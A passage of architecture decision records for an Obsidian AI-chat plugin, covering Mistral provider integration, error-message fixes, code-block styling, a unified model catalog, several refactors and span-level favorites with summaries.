- Every two-way ternary found in the audit above was converted to an **exhaustive `switch`** with a `default: { const exhaustiveCheck: never = provider; throw ... }` case — mirroring the "single source of truth" motivation `models/knownModels.ts` already documents for `KNOWN_MODELS`. New `resolveDefaultModelForProvider()` (`models/knownModels.ts`) centralizes the model-default resolution that used to be an inline ternary at each of its two call sites; `main.ts` gained a matching `hasApiKeyFor(provider)` exhaustive-switch helper for the API-key-presence check; `settings.ts`'s `updateTempEffortAvailability()` and `ConversationSettingsModal.ts`'s `updateParamAvailability()` were both rewritten as exhaustive switches covering all three providers.
- `services/MistralService.ts` (new) extends `BaseProvider`, implementing the same five focused abstract members plus `streamMessage` that `AnthropicService`/`OpenAIProvider` do. It uses the SDK's `MistralCore` class plus the standalone `chatComplete`/`chatStream` functions (`@mistralai/mistralai/funcs/*.js`, unwrapped via `unwrapAsync`) rather than the full `Mistral` client class — the SDK's own `FUNCTIONS.md` documents this "tree-shakeable standalone functions" surface as the intended shape for bundle-size-conscious runtimes, which an Obsidian plugin is. Direct type inspection confirmed two things that let this pass be more complete than originally planned: Mistral's chat API has a native `system`-role message on every model (no OpenAI-o-series-style "inject as leading user message" workaround needed), and the `reasoningEffort` request field carries **no per-model restriction** anywhere in the installed types — unlike OpenAI's `reasoning_effort`, which is genuinely rejected outside the o-series. Both findings meant the plan's "defer effort" non-goal was reversed mid-implementation: `MistralService` wires `reasoningEffort` unconditionally, gated by a always-`true` `supportsMistralEffort()` (documented as such, not a placeholder for a future allow-list). PDF attachments remain out of scope this pass, as planned — unlike the effort case, no SDK type evidence surfaced either way, so `MistralService` shows a `Notice(t("mistralPdfUnsupported", {count}))` warning (not a silent drop) when PDFs are attached to a Mistral conversation.
- `models/knownModels.ts` gained `KNOWN_MODELS.mistral` (Mistral Large/Small, Codestral, Magistral Medium), `MODEL_ABBREVIATIONS` entries, and `MISTRAL_REASONING_MODELS`/`isMistralReasoningModel()` mirroring `REASONING_MODELS`/`isReasoningModel()` — Magistral (Mistral's reasoning line, analogous to OpenAI's o-series) spends output-budget tokens on internal reasoning the same way, confirmed via research that it can consume "2-5x" a standard call's output tokens, so `resolveDefaultMaxTokens()` (`promptConstants.ts`) now checks `isReasoningModel(model) || isMistralReasoningModel(model)` to pick the larger `DEFAULT_MAX_TOKENS_REASONING` for either provider's reasoning line.
- `LLMRouter`'s constructor gained a third `mistral: MistralService` parameter; its `Object.values()`-based `updateSettings`/`abort` loops needed no change, confirming the abstraction's original design intent. `main.ts` gained `plaintextMistralKey`, `MistralService` instantiation, and `setMistralKey()` mirroring the existing two key-setters exactly (no legacy-ciphertext migration path needed — Mistral has no history to migrate). `models/settings.ts` gained `mistralSecretName`/`defaultMistralModel`. `settings.ts`/`ConversationSettingsModal.ts` gained UI parity (key field, model dropdown, provider option). `services/TemplateLoader.ts`'s provider frontmatter validation literal was widened to accept `"mistral"`.

**Decision, two bonus shared-code fixes (not in the original plan, found during SDK type/error-class inspection):** Mistral's SDK uses different error conventions from Anthropic/OpenAI's — a client-aborted request throws `RequestAbortedError` (name `"RequestAbortedError"`, not the `"AbortError"` name Anthropic/OpenAI both use), and Mistral's own `MistralError` exposes the HTTP status as `.statusCode`, not the `.status` both other SDKs use. Both `services/retry.ts` (`ABORT_ERROR_NAMES`) and `services/apiError.ts` (`classifyApiError`) are shared across all three providers, so left unfixed these would have caused two real, silent Mistral-specific bugs: a user-initiated Stop click during a Mistral stream would have been misclassified as a genuine error (falling through `ABORT_ERROR_NAMES`'s name check) rather than a clean cancellation, and a real Mistral API error (e.g. an invalid key, 401) would have been misclassified as `"network"` (falling through the `.status`-only check to the "no status property" branch) rather than the correct `"invalid_key"` class, showing the user the wrong error message. `ABORT_ERROR_NAMES` gained `"RequestAbortedError"`; `classifyApiError` now reads `errRecord.status ?? errRecord.statusCode`.

**Decision, esbuild bundling:** Building against the installed SDK surfaced (only at `npm run build` time, not at `tsc -noEmit`) that `@mistralai/mistralai` unconditionally imports `@opentelemetry/api` — an interfaces-only, lightweight optional peer dependency — through an internal `ClientSDK` → `SDKHooks` → `initHooks()` → `TracingHook` chain that both the full `Mistral` client class *and* the leaner `MistralCore` construct at instantiation time, regardless of whether telemetry is ever used. (First hypothesis — that this was pulled in only via the full class's `.beta`/observability getters, and that `MistralCore` alone would avoid it — was tested by switching to `MistralCore` and rebuilding; the exact same resolution error persisted, disproving it. Root cause was found by tracing the compiled JS import graph directly via `grep -rln "extra/observability"` rather than trusting the types.) The fix is `npm install @opentelemetry/api` as a real dependency — confirmed lightweight (2.8MB, zero new vulnerabilities, interfaces-only). `MistralService.ts` still uses the leaner `MistralCore` + standalone-function API rather than reverting to the simpler full `Mistral` class, since that remains the SDK-documented best practice for a bundle-size-conscious environment even though it didn't turn out to be the fix for this particular error.

**Consequence:** Adding a fourth provider in the future will fail to compile at every ternary-turned-switch site until that provider's branch is added, closing the exact bug class this ADR's audit found — a real regression check for this: switching `defaultProvider` to Mistral now correctly resolves Mistral's own default model and settings, not Anthropic's, confirmed by `tests/knownModels.test.ts`'s new `resolveDefaultModelForProvider` coverage. Mistral gets full streaming, tool-calling, and temperature/effort/maxTokens parity with Anthropic/OpenAI — a more complete first pass than originally planned, because direct SDK type inspection (rather than assuming from public docs) found genuine capability (native system role, unrestricted `reasoningEffort`) instead of the absence the plan defensively assumed. The known cost: bundled `main.js` grew from 340KB to 680KB (roughly doubling) — `@mistralai/mistralai` plus its now-required `@opentelemetry/api` dependency is a meaningfully larger addition than either existing SDK was individually. This is recorded here as a known, accepted tradeoff of the integration, not a hidden regression. Test coverage: new `tests/MistralService.test.ts` (streaming happy path, temperature/reasoningEffort/maxTokens request shaping across all three resolution levels, tool-call round trip with cross-round usage summing, the abort-during-pending-tool-confirmation regression class per ADR-030, the bounded-tool-loop regression class per ADR-031, and the PDF-attachment warning path) mirrors `AnthropicService.test.ts`/`OpenAIProvider.test.ts`'s style but mocks the SDK's standalone-function module paths (`@mistralai/mistralai/core.js`, `funcs/chatComplete.js`, `funcs/chatStream.js`, `types/fp.js`) rather than a single mockable client class, since Mistral's leaner API surface has no such class to mock against. `tests/knownModels.test.ts` extended for `isMistralReasoningModel`/`supportsMistralEffort`/`resolveDefaultModelForProvider`. PDF support for Mistral and vision/image input remain explicit non-goals of this pass, deferred as follow-ups rather than guessed at.

---

### ADR-046 — Code-block/blockquote visual tokens unified with the app's existing "framed box" convention; new blockquote styling; stale doc references corrected

**Status:** Active

**Context:** The user shared three screenshots of AI-message rendering and said the code-block style didn't fit Pythia's design system. Investigation found this was actually two separate, differently-caused issues bundled under one complaint. First, fenced ``` code blocks (`.p-code-frame`) already had deliberate, ADR-004/ADR-012-documented Pythia CSS — but its background token, `var(--code-background)`, was never reconciled against the rest of the app: two other components that solve the identical visual problem (a bordered content frame — `.pythia-tool-call`, the tool-call confirmation chip, and `.p-msg-optimize-result`, the prompt-optimizer result bubble) already use `background: var(--background-secondary); border: 1px solid var(--background-modifier-border); border-radius: 6px;`, an established convention `.p-code-frame` didn't follow despite solving the same problem. Second, blockquotes (an LLM-quoted statement, with a fenced code block nested inside it, per one screenshot) had **zero** custom Pythia CSS at all — confirmed via grep, `blockquote` appeared nowhere in `styles.css` — so the purple-tinted left bar and italic text the user saw was pure unstyled Obsidian theme default; the nested code block inside it was already correctly wrapped and styled by the existing `.p-code-frame` logic (`decorateCodeBlocks` in `sidebar.ts` selects `pre` elements anywhere in the subtree, blockquote-nested or not), so only the blockquote wrapper itself needed work. Separately, both `CLAUDE.md` and `docs/design.md` cited `docs/pythia-v3.html` ("visual reference — open in browser before any UI work") and `docs/design-system.css` ("token definitions") as mandatory pre-work references; neither file exists in the repo or its git history — confirmed by a direct search including `git log --all`. The user asked to proceed without them, using `CLAUDE.md`'s approved-token table and `docs/design.md`'s prose as the source of truth, and to correct the stale references.

The user also asked for three specific additions while this area was already being touched: a small icon indicating a block is code, correctly and consistently sized copy/copy-confirmed icons, and no green for the copy-confirmed state.

**Decision:**
- **Background token unification** (`styles.css`): `var(--code-background)` → `var(--background-secondary)` at both use sites (`.p-summary-panel-body pre`, `.p-code-frame > pre`). No new token was added to CLAUDE.md's approved table — `--background-secondary` was already on it; the fix is reuse, not addition. `font-family: var(--font-monospace)` was also made explicit on both rules (previously relied on Obsidian's own default `pre`/`code` styling).
- **Dead-variable cleanup** (`styles.css`): `var(--scrollbar-thumb-bg, rgba(128,128,128,0.25))` (3 occurrences — `.p-code-frame > pre`, `.p-ai-body [class*='block-language-']`, `.p-scroll-frame`) referenced a custom property never defined anywhere in the repo, always silently resolving to its fallback. Simplified to the literal `rgba(128,128,128,0.25)`, matching the sibling `::-webkit-scrollbar-thumb` rules that already used the literal directly. Zero visual change — pure correctness cleanup, done while already touching this exact code.
- **New blockquote styling** (`styles.css`, `.p-ai-body blockquote, .p-summary-panel-body blockquote`): `border-left: 3px solid var(--background-modifier-border)` — the app's existing all-purpose divider/border token, deliberately **not** `var(--color-accent)`, since accent is reserved for interactive/active elements (user bubble, buttons, hover states) per CLAUDE.md's token table, and a blockquote is passive quoted content, not an interactive affordance. `padding-left: var(--s3)`, `margin: var(--s1) 0` — spacing-grid values matching the section's other block elements. `font-style: normal; color: var(--text-muted)` — overrides Obsidian's default italic (this app uses italics nowhere else) and marks quoted content as secondary text. No background/box on the wrapper — keeps the "AI message: plain text, no container" principle for the wrapper itself; a `.p-code-frame`-wrapped code block nested inside is unaffected and keeps its own box.
- **Inline single-backtick code** (`styles.css`, `.p-ai-body code:not(pre code), .p-summary-panel-body code:not(pre code)`): previously inherited Obsidian's own inline-code background/padding/radius by default (only `font-size` was overridden). Now explicitly `background: var(--background-secondary); border-radius: 4px; padding: 1px 4px; font-family: var(--font-monospace)` — same background token as block code, `4px` radius matching `.p-code-btn`'s already-established small-control radius. The `:not(pre code)` guard is required so this doesn't stack a second background on top of `.p-code-frame > pre`'s own background for code already inside a fenced block.
- **Code-block type indicator icon** (`sidebar.ts`'s `decorateCodeBlocks()`, `styles.css`'s new `.p-code-type-icon`): a small, **permanently visible** (not hover-gated like the copy button) Lucide `code-2` glyph pinned to the top-left corner of `.p-code-frame`, via `setIcon()` — mirrors the copy button's top-right position, and uses `setIcon()` rather than a custom inline SVG since CLAUDE.md's inline-SVG exception is reserved for the four named design-system icons (attach/save/sparkle/`#`), and this is a passive Obsidian-chrome-style glyph like the copy button already is. Scoped to fenced text blocks only — diagram blocks (`[class*='block-language-']`) are skipped, since a rendered Mermaid/PlantUML diagram is already visually self-identifying. Because it's always visible (not hover-revealed), `.p-code-frame > pre`'s top padding was widened (`8px 10px` → `22px 10px 8px`) to reserve a clear strip so the icon never overlaps the first line of code — the copy button didn't need this because it only appears on hover/touch, over content the user has already scrolled past visually.
- **Copy/copy-confirmed icon sizing and color** (`styles.css`'s `.p-code-btn`): the hit area (`22×22px`) was already fixed, but the icon *glyph* itself was never constrained — `setIcon()` swaps between the "copy" and "check" (copy-confirmed) Lucide icons, which don't share identical proportions, so the two states could render at visibly different sizes. Added `.p-code-btn svg { width: 14px; height: 14px; }`, applying equally to `.p-diag-copy` (diagram copy button) since it already shares the `.p-code-btn` class, and matching the same `14px` size on the new type icon so both corners of the frame read as one consistent icon language. `.p-code-copy.copied`'s color changed from `var(--color-green)` to `var(--color-accent)`, per explicit user instruction — accent is the token this app already uses for interactive/confirmation feedback (send button, hover states); green remains in the app (`.pythia-tool-call-link`, a tool-call "done" state) but for a distinct, persistent semantic state, not a momentary click acknowledgment, so reusing it here would have conflated two different kinds of feedback.
- **Stale doc references corrected**: `CLAUDE.md`'s repo-structure listing and design-system section, and `docs/design.md`'s header, no longer cite `docs/pythia-v3.html`/`docs/design-system.css`. `docs/design.md` is now named explicitly as the single source of truth for design rules in both places.

**Consequence:** Fenced code blocks now visually match the app's other framed-content components instead of using a one-off token; a blockquote (an increasingly common LLM output shape) finally has deliberate Pythia styling instead of rendering as raw, unreviewed Obsidian-theme default; code blocks are now self-identifying via a persistent icon even when collapsed/scrolled past the copy affordance; the copy-confirmation glyph is reliably sized and stays within the app's existing token language instead of introducing an unreviewed one-off green. `CLAUDE.md` and `docs/design.md` no longer point contributors at two files that were cited as mandatory pre-reading but have never existed in this repo. No TypeScript logic changed beyond the one new DOM element in `decorateCodeBlocks()` — `sidebar.ts`'s existing pre-wrapping/copy-button/drag-to-pan logic is otherwise untouched. No test coverage added — `sidebar.ts` and `styles.css` remain outside this codebase's unit-test suite (consistent with every prior UI-only ADR); verified via `tsc`/build/lint plus a manual checklist (fenced code block shows the type icon immediately without overlapping code text, copy → check swap is same-size and accent-colored, a blockquote renders with a neutral bar and no italic, a blockquote containing a fenced code block shows both correctly, inline single-backtick code gets a subtle background chip without doubling up inside a fenced block, and diagram blocks do not receive the type icon).

---

### ADR-047 — `buildStreamErrorMessage()` stops discarding the real diagnostic message for status-less errors

**Status:** Active

**Context:** A user ran a template (`provider: anthropic`, `model: claude-opus-4-8`, `effort: high`, a PDF attached) and got "Network error. Check your internet connection." even though their internet was fine. Root-caused by reading the installed `@anthropic-ai/sdk@0.40.1` directly (same discipline as ADR-041/ADR-045 — verify against real SDK code, not assumption): the SDK's own `APIError.generate(status, ...)` (`node_modules/@anthropic-ai/sdk/error.js`) collapses **any** status-less error into `APIConnectionError`, including two cases with nothing to do with the user's own connectivity — a mid-stream SSE `error` event (the stream already started with a 200; the backend reports a problem, e.g. capacity/overload, over the SSE channel itself, `streaming.js:59-61`), and `MessageStream`'s own catch-all, which re-wraps *any* exception thrown while processing the stream as a bare, status-less `AnthropicError` (`lib/MessageStream.js:40-58`). Verified directly via `node -e` that neither class overrides `.name` (both report `"Error"`), so `classifyApiError`'s `TypeError` check doesn't catch them — they fall straight through its broader `status === undefined → "network"` fallback (`services/apiError.ts:36`), same bucket as a real DNS/fetch failure. That classification isn't itself wrong for retry purposes — `isRetryableError` already treats `"network"` and `"server_error"` identically, so retries already happened correctly before the user ever saw a Notice. The actual bug was one step downstream: `sidebar.ts`'s `onError` callback discarded `error.message` entirely for the `"network"` class and substituted a hardcoded claim about the user's own connection, even though `.message` already held the real diagnostic text (for the SSE case, the backend's actual error payload).

ADR-030 previously reviewed this exact fallback and deliberately declined to add classification heuristics there ("adding a heuristic there would be speculative") — but that review only examined the `instanceof TypeError` branch (tied to the abort-signal-null bug it was fixing at the time), not this second, broader `status === undefined` fallback. This ADR doesn't reverse ADR-030's restraint or add a heuristic to `classifyApiError` itself — classification stays exactly as-is, `"network"` and all. The fix is narrower and doesn't require guessing *why* an error is status-less: stop throwing away diagnostic text the app already has.

**Decision:** The switch previously inlined in `sidebar.ts`'s `onError` callback moved, unchanged in behavior for every other case, into a new `buildStreamErrorMessage(error: Error, model: string): string` in `services/apiError.ts` — colocated with `classifyApiError()`, which it calls, and covered by the same test file (`tests/apiError.test.ts`) rather than left untestable inside `sidebar.ts` (which has no dedicated unit-test suite). For the `"network"` class specifically: if `error.message` is present, it's shown via a new `networkErrorDetail` locale key (`"Request failed: {{detail}}"`) instead of the generic connectivity claim; the original `networkError` string is kept only as a last-resort fallback for the rare case there's truly no message at all. Messages longer than 160 characters are truncated for Notice display (raw SDK/SSE payloads can be verbose JSON) — the untruncated error is already unconditionally logged via `sidebar.ts`'s existing `console.error("[Pythia] stream error:", error)`, unaffected by this change. `classifyApiError`, `retry.ts`, and every provider service file are untouched — retry behavior was already correct; this is purely a messaging fix for what happens after retries are exhausted.

**Consequence:** Users now see the real cause of a failed request instead of an assertion about their own internet connection that may well be false — for the triggering case (an overload/capacity error arriving mid-stream on a large `effort: high` request), the actual backend error text is now visible instead of a generic, misleading string. `services/apiError.ts` importing `../i18n` (a new dependency for that file, though already an established pattern elsewhere in `services/`, e.g. `BaseProvider.ts`) meant `tests/retry.test.ts` — which imports `retry.ts`, which imports `apiError.ts` — needed a minimal `vi.mock("../i18n", ...)` added, since `i18n.ts` reads `window.moment` at module load time and `window` doesn't exist in Vitest's Node environment; this mirrors the mock pattern already used in every provider test file. New tests in `tests/apiError.test.ts` cover `buildStreamErrorMessage`'s `ToolLoopLimitError` special-case, each unchanged friendly-string class, the `"network"` detail-surfacing behavior (including truncation), and the no-message fallback. While making this edit, an unrelated doc-integrity issue from the prior session was also fixed in passing: ADR-045's closing "Consequence" paragraph had been displaced to the very end of this file (after ADR-046) by an imprecise edit; it's now back in its correct place immediately after ADR-045's own content.

---

### ADR-048 — Unified model catalog replaces five parallel data structures

**Status:** Active

**Context:** `models/knownModels.ts` maintained five independently-updated data structures: `KNOWN_MODELS` (per-provider model lists), `MODEL_ABBREVIATIONS` (display labels), `REASONING_MODELS`/`isReasoningModel()` (OpenAI reasoning gate), `ANTHROPIC_NO_TEMPERATURE_MODELS`/`supportsTemperature()` (temperature deny-list), and `ANTHROPIC_EFFORT_MODELS`/`supportsEffort()` (effort allow-list). Adding a model required touching up to 5 separate lists, with no compiler signal if one was missed — the exact bug class that caused #51 (o4-mini) and #86 (temperature on new Anthropic models). The dead `o1`/`o1-mini` entries (removed from OpenAI's API, never reachable) were still present in `REASONING_MODELS`.

**Decision:** All five structures replaced by a single `MODEL_CATALOG: ModelInfo[]` array. Each entry carries the model `id`, `provider`, `abbreviation`, and boolean flags: `noTemperature`, `supportsEffort`, `isReasoning`, `isMistralReasoning`, `hidden`. All existing exports (`KNOWN_MODELS`, `MODEL_ABBREVIATIONS`, `isReasoningModel()`, `isMistralReasoningModel()`, `supportsTemperature()`, `supportsEffort()`, `supportsMistralEffort()`, `resolveDefaultModelForProvider()`) are now computed from `MODEL_CATALOG` via `.filter()` and `.find()` calls, preserving every call site's API unchanged. Dead `o1`/`o1-mini` entries removed.

**Consequence:** Adding a model is a one-line addition to one array. Model capability flags are co-located with the model ID, so it's impossible to list a model as selectable without also declaring its capabilities — the gap that caused #51 and #86 is structurally closed. All existing tests pass unchanged.

---

### ADR-049 — BaseProvider `assistantLabel` and `resolveModel` made concrete with default implementations

**Status:** Active

**Context:** `BaseProvider` declared `assistantLabel` and `resolveModel(override?)` as abstract, requiring every provider to implement them. In practice, `OpenAIProvider` and `MistralService` both returned `"Assistant"` from `assistantLabel`, and all three providers' `resolveModel` implementations were identical one-liners delegating to `resolveDefaultModelForProvider()` — three copies of the same code.

**Decision:** `assistantLabel` is now a concrete getter on `BaseProvider` returning `"Assistant"`. Only `AnthropicService` overrides it (returns `"Claude"`). `resolveModel(override?)` is now a concrete method on `BaseProvider` that calls `resolveDefaultModelForProvider(this.providerType, this.settings)`, using the new `providerType: Provider` field set by the constructor. Removed the redundant overrides from `OpenAIProvider`, `MistralService` (both `assistantLabel` and `resolveModel`), and `AnthropicService` (`resolveModel` only). Also removed the pass-through `streamMessage` wrapper from `BaseProvider` (consolidated into the inherited `streamMessage` from the template method).

**Consequence:** Fewer lines per provider. Adding a fourth provider only requires implementing `resetClient`, `fastModel`, `callUtility`, and the three streaming hooks — `assistantLabel` and `resolveModel` are inherited for free unless the provider needs custom behavior.

---

### ADR-050 — `buildUI` decomposed; `DeleteFileModal` and `CodeBlockDecorator` extracted from sidebar

**Status:** Active (extends ADR-018)

**Context:** `sidebar.ts`'s `buildUI()` was ~380 lines of sequential DOM construction — header, chat area, and input area built in one monolithic method. Additionally, `DeleteFileModal` (a `Modal` subclass) was defined inline in `sidebar.ts`, violating the project rule that all modals go in `suggest/`. Code block decoration (4 methods: `decorateCodeBlocks`, `fixDiagramSvgSize`, `wrapInScrollFrame`, `attachDragToPan`) was tightly coupled to `sidebar.ts` despite being self-contained rendering logic with no view-state dependencies.

**Decision:** `buildUI()` split into three builder methods: `buildHeader()`, `buildChatArea()`, `buildInputArea()`. Each returns `void` and appends to the container. `buildUI()` is now a 4-line coordinator that empties the container, adds the class, and calls the three builders. `DeleteFileModal` extracted to `suggest/DeleteFileModal.ts`. Code block decoration extracted to `ui/CodeBlockDecorator.ts` as four exported functions: `decorateCodeBlocks`, `stampSvgSize` (renamed from `fixDiagramSvgSize` for clarity), `wrapInScrollFrame`, `attachDragToPan`. A `scrollToTop()` helper replaced 3 duplicate `messagesEl.scrollTop = 0` blocks.

**Consequence:** `sidebar.ts` reduced from ~2,342 to ~2,028 lines. The builder methods are navigable by name without scrolling through unrelated DOM construction. Code block decoration is independently readable and could be unit-tested in the future. This is a continuation of ADR-018's decomposition, reaching into the areas that session identified as "the remaining DOM coupling" — the builder split works because it follows the natural sequential structure (header then chat then input) rather than trying to extract interleaved state.

---

### ADR-051 — `createConversation` changed from positional parameters to options object

**Status:** Active

**Context:** `main.ts`'s `createConversation()` took 8 positional parameters (`name`, `systemPrompt`, `contextNotes`, `templateId`, `provider`, `model`, `maxTokens`, `outputFolder`). Most call sites passed only `name` with the rest defaulting, but the template-driven path passed most of them — requiring careful positional alignment with `undefined` gaps. The URI "template" handler was missing `outputFolder` and `writeMode` entirely.

**Decision:** Changed to a single options object: `createConversation(opts: { name, systemPrompt?, contextNotes?, templateId?, provider?, model?, maxTokens?, outputFolder? })`. All 10+ call sites updated. Added `createConversationFromTemplate(tpl, contextNotes?)` helper that encapsulates the template-to-options mapping (including `outputFolder`, `writeMode`, `temperature`, `effort` post-creation assignments), replacing duplicated template-handling logic at two call sites. Added `resolveTemplateContext()` private helper for template context-note resolution. Deleted dead `cmdCopyConversationLink()`. Fixed the URI "template" handler to use `createConversationFromTemplate()`, inheriting the `outputFolder`/`writeMode` it was previously missing.

**Consequence:** Adding a new field to conversation creation is a non-breaking change (add an optional property). Call sites are self-documenting (`{ name: "..." }` vs. positional). The template-creation path is DRY and correct by construction — the URI handler bug (missing `outputFolder`/`writeMode`) was fixed as a natural consequence of the refactor, not a separate patch.

---

### ADR-052 — Codebase audit: 22-finding cleanup

**Status:** Active

**Context:** A comprehensive audit of the codebase identified 22 findings across critical, medium, low, and dead-code categories. Rather than addressing them in separate PRs, all were fixed in a single pass to minimize churn.

**Decision:** Key changes:
- **AbortController race** (BaseProvider): capture the controller in a local const and only null the instance field if it still points to the same controller, preventing a second concurrent request from nulling the first's abort handle.
- **ConversationStore snapshot-based dirty clearing**: replaced `clearDirty()` (which unconditionally emptied the set) with `snapshotDirty()` / `clearDirtySnapshot(snapshot)` so IDs added between the snapshot and the async `saveData()` completion survive for the next persist cycle. Added `cancelPendingPersist()` for `reloadFromDisk()`.
- **writeMode enforcement**: `ToolHandler.execute()` now accepts an optional `allowedTools` set; `sidebar.ts` derives it from `conv.writeMode` via `ToolHandler.allowedToolNames()`.
- **Fork field preservation**: `cmdForkConversation` now copies `contextNotes`, `resumeMode`, `outputFolder`, and `writeMode` from the source.
- **Dead code removal**: `supportsMistralEffort()` (always returned true), `getActiveConversationId()`, `getLastAssistantMessage()`, ~120 lines of dead CSS selectors.
- **Focus-visible accessibility**: added `button:focus-visible` rule (WCAG 2.4.7) to replace the blanket `outline: none`.
- **i18n lazy init**: locale detection deferred to first `t()` call, avoiding a module-load-order dependency on `moment`.
- **TemplateLoader validation**: frontmatter `name`, `model`, and `max_tokens` validated at the system boundary.

**Consequence:** No behavioral changes for users. ConversationStore's API is narrower and race-safe. Dead code removed reduces maintenance surface. Focus-visible restores keyboard accessibility.

---

### ADR-053 — LLM response quality audit: 10-finding implementation

**Status:** Active

**Context:** A structured audit of the LLM prompt-construction and response-quality pipeline identified 10 areas where the plugin's defaults, prompt engineering, or context management produced shallow or suboptimal LLM responses. Findings spanned: empty default system prompt, passive grounding instruction, notes buried in user message, no hybrid resume mode, no context window budget enforcement, heading-only chunking, small chunk threshold, no first-chunk inclusion, imprecise CJK token estimation, and no default effort level.

**Decision:** All 10 findings implemented in a single pass:

1. **Default system prompt** (`promptConstants.ts`): `DEFAULT_SYSTEM_PROMPT` provides explicit depth instructions — comprehensive answers, structured sections, specific details, and tone matching for simple questions. `buildSystemPrompt` always includes a system prompt (falling back to the default when none is set).

2. **Structured grounding instruction** (`promptConstants.ts`): `GROUNDING_INSTRUCTION` replaces the previous one-liner, instructing the model to synthesize across notes, cite paths, analyze rather than summarize, and explicitly flag missing information.

3. **Notes in system prompt** (`BaseProvider.ts`): Attached note content moved from the user message to the system prompt (`systemPrompt + attachedContent`), giving the model stable reference material it can attend to across the full conversation rather than treating it as one-shot user input.

4. **Hybrid resume mode** (`messageUtils.ts`, `types.ts`, `settings.ts`, locale files, `ResumeModeModal.ts`): New `"hybrid"` mode sends the summary (in system prompt) plus the last 6 messages (`HYBRID_TAIL_COUNT`), balancing cost savings with recent-detail fidelity. Added to the resume modal, settings dropdown, and template frontmatter validation.

5. **Context window budget trimming** (`messageUtils.ts`, all three providers): `trimHistoryToBudget()` trims oldest messages when estimated tokens exceed `contextWindow - outputBudget - systemPromptTokens`. `models/knownModels.ts` gained per-model `contextWindow` values (Anthropic 1M, OpenAI gpt-4.1 1M / gpt-4o 128K / o-series 200K, Mistral 128K / Codestral 256K) and a `getContextWindow()` accessor.

6. **Paragraph-level fallback chunking** (`noteChunking.ts`): `chunkByParagraphs()` splits heading-less notes on `\n{2,}` boundaries, enabling relevance-filtered excerpting for notes that use paragraphs instead of headings.

7. **Raised chunk threshold** (`noteChunking.ts`): `NOTE_CHUNK_THRESHOLD_CHARS` raised from 4000 to 12000 — the previous threshold was too aggressive, excerpting notes that could fit whole in the context window.

8. **Always-include-first-chunk** (`noteChunking.ts`): `selectRelevantChunks` now always includes the first chunk (order 0) for framing context before filling remaining budget with highest-scoring chunks.

9. **CJK-aware token estimation** (`messageUtils.ts`): `estimateTokensFromText()` now uses a weighted heuristic — ASCII at ~4 chars/token, non-ASCII at ~1.5 chars/token — instead of a flat ÷4 that undercounted CJK/non-Latin text by 2–3×.

10. **Default effort "high"** (`models/settings.ts`): `DEFAULT_SETTINGS.effort` set to `"high"` so new conversations default to substantive responses without requiring manual configuration.

**Consequence:** LLM responses should be materially deeper and better-grounded for the same conversation inputs. The hybrid resume mode gives users a middle ground between the cost of full history and the quality loss of summary-only. Context window budget enforcement prevents silent truncation on long conversations. The chunk threshold and first-chunk inclusion changes preserve more note content by default while still excerpting truly large notes intelligently.

---

### ADR-054 — Favorites become highlighted text spans

**Status:** Active

**Context:** Favorites were whole-message references (`Favorite { messageId, name }`) toggled by a ☆/★ button under each assistant message; the navigator's "Starred" section jumped to the message row. Users wanted to favorite an arbitrary *span* of text within a conversation, keep it visibly highlighted, and jump back to the exact start of that text — not just to the message that contained it.

**Decision:** Replace message-level favorites with span-level highlight favorites.

1. **Data model** (`models/types.ts`): `Favorite` gains `id`, `text` (the exact selected string), `occurrenceIndex` (which occurrence of `text` within the message, disambiguating duplicates), and `createdAt`. `messageId`/`name` remain. `text`/`occurrenceIndex` are optional so legacy favorites stay representable.

2. **Text, not offsets** (`ui/HighlightPainter.ts`): The message body is produced by `MarkdownRenderer` and re-created on every render, so source-markdown character offsets do not map onto the rendered DOM. Favorites therefore store the exact selected text and are re-located at paint time by walking the body's text nodes (`findRange`). A selection frequently crosses element boundaries, so painting splits the range per text node and wraps each fragment in its own `mark.p-highlight` (rather than `Range.surroundContents`, which throws on boundary-crossing ranges). `repaintBody` runs after every render path (message render, user bubble, favorite add/remove).

3. **Creation via selection** (`sidebar.ts`): The per-message star is removed; a "Favorite" button joins the existing selection toolbar (Copy/Insert/Inbox/Fork). Selections must stay within one message (rejected otherwise with a Notice). Selecting inside an existing highlight toggles it off.

4. **Jump precision** (`sidebar.ts` `scrollToFavorite`): Prefers the painted mark, falls back to re-finding the text, then to the message top.

5. **Legacy favorites** (`services/persistence.ts` `normalizeFavorites`, run from `parseConversations`): Existing `{ messageId, name }` favorites are kept and assigned an `id`; with no `text` they list in the navigator and jump to the message top (no painted highlight). Malformed entries missing `messageId` are dropped. No data loss, no fabricated spans.

**Alternatives rejected:** Storing character offsets (fragile across re-render); auto-converting legacy favorites into whole-message highlights (visually noisy, misrepresents intent); dropping legacy favorites (data loss).

**Consequence:** Favoriting is finer-grained and visually persistent. A new `happy-dom` dev dependency backs DOM-based unit tests for `HighlightPainter`. The token line under AI messages no longer carries a star (shows only token counts when present). i18n keys `addToFavorites`/`removeFromFavorites`/`navNoStarred` were replaced by `favoriteBtn`/`removeHighlight`/`favoriteSpanSingleMessage`/`navNoFavorites`.

---

### ADR-055 — Summarize a conversation's favorites into learnings + actions

**Status:** Active

**Context:** Favorites are the spans a user hand-picks as a conversation's most important insights (ADR-054). They wanted those consolidated into something that aids retention and drives action, rather than re-reading scattered highlights.

**Decision:** Add a per-conversation "summarize favorites" synthesis that reuses the existing utility-call machinery.

1. **Input** (`services/messageUtils.ts` `buildFavoritesDigest`): a pure function (so it lives in the vitest coverage set, unlike provider classes) that pairs each favorite with its nearest preceding user question, orders blocks by message position, uses `fav.text` for span favorites and full message content for legacy ones, skips favorites whose `messageId` no longer resolves, and returns `""` when nothing is usable.

2. **Generation** (`BaseProvider.generateFavoritesSummary`, routed by `LLMRouter`/`LLMProvider`): mirrors `generateSummary` — the conversation's own model (a high-value synthesis, not a `fastModel` micro-task), `maxTokens` 1536, prompt fixed to two Markdown sections (`## Key learnings` synthesized+deduplicated, `## Action items` as `- [ ]` checkboxes), grounded in the digest.

3. **Output** (`suggest/FavoritesSummaryModal.ts`): modal preview of the rendered Markdown with Copy / Save-to-note / Regenerate; result cached on `Conversation.favoritesSummary` for instant reopen. Save-to-note goes through `NoteWriter.saveFavoritesSummaryNote`.

4. **Triggers**: a ✦ action in the navigator Favorites header (`ui/NavigatorController.ts`, via a new `NavigatorDeps.summarizeFavorites`) and a `Pythia: Summarize favorites` command (`main.ts`, also in the command hub).

**Alternatives rejected:** auto-save straight to a note (no preview/iteration); a pinned in-conversation panel (more UI surface, duplicates the resume-summary bar); a new dedicated summary prompt constant (the inline-literal style matches the other `generate*` methods); cross-conversation "summarize all favorites everywhere" (out of scope — the request was per-conversation).

